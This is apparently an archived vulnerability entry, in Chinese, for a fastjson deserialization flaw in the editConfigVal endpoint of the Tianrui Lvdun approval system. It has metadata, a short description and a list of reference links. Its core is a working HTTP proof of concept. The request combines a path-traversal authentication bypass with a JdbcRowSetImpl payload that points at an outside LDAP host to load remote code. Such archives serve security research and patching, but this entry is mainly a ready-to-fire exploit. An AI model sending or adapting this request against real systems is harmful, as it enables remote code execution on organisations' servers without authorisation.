---
title: 天锐绿盾审批系统 editConfigVal fastjson 反序列化漏洞
cve: ''
severity: 高危
type: 不安全的反序列化
vendor: 天锐绿盾
product: 天锐绿盾审批系统
published: '2025-12-25'
poc: Public
language: http
source: https://vip.vulbox.com/detail/2004016069756456960
biupoc_url: https://poc.biu.life/ti/HLy4kNF5_ef6SnOEcNNuxyyrrSQ7q3yCb6O6xi1hyKWTSmCJmoHGEv06-raW6mPqyImYRLnU6BeeBFfdjHyk4hESR64K8sWasQChQNqETJjaHNv7NcDuC_iPSSjW
references:
- https://mrxn.net/jswz/trwfe-editConfigVal-fastjson-rce.html
- https://www.gm7.org/archives/22424
- https://mrxn.net/jswz/trwfe-asign-rce.html
- https://mrxn.net/jswz/trwfe-mergeQuery-rce.html
- https://mrxn.net/jswz/trwfe-fileopen-record-rce.html
- https://mrxn.net/jswz/trwfe-findUserTrustees-rce.html
- https://mrxn.net/jswz/trwfe-update-rce.html
- https://mrxn.net/jswz/trwfe-endCallback-rce.html
- https://cn-sec.com/archives/tag/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE
---

# 天锐绿盾审批系统 editConfigVal fastjson 反序列化漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HLy4kNF5_ef6SnOEcNNuxyyrrSQ7q3yCb6O6xi1hyKWTSmCJmoHGEv06-raW6mPqyImYRLnU6BeeBFfdjHyk4hESR64K8sWasQChQNqETJjaHNv7NcDuC_iPSSjW) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：不安全的反序列化
- **影响产品**：天锐绿盾审批系统
- **收录日期**：2025-12-25
- **PoC 状态**：Public

## 描述

天锐绿盾审批系统 editConfigVal fastjson 反序列化漏洞

## PoC

```http
POST /trwfe/login.jsp/.%2e/rest/conf/editConfigVal HTTP/1.1
Host: 
Content-Type: application/json

{
    "@type": "com.sun.rowset.JdbcRowSetImpl",
    "dataSourceName": "ldap://gobygo.net/A4",
    "autoCommit": true
}
```

独立文件：[`pocs/2025/2025_天锐绿盾审批系统-editconfigval-fastjson-反序列化漏洞.http`](../../pocs/2025/2025_天锐绿盾审批系统-editconfigval-fastjson-反序列化漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/2004016069756456960
- https://mrxn.net/jswz/trwfe-editConfigVal-fastjson-rce.html
- https://www.gm7.org/archives/22424
- https://mrxn.net/jswz/trwfe-asign-rce.html
- https://mrxn.net/jswz/trwfe-mergeQuery-rce.html
- https://mrxn.net/jswz/trwfe-fileopen-record-rce.html
- https://mrxn.net/jswz/trwfe-findUserTrustees-rce.html
- https://mrxn.net/jswz/trwfe-update-rce.html
- https://mrxn.net/jswz/trwfe-endCallback-rce.html
- https://cn-sec.com/archives/tag/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE
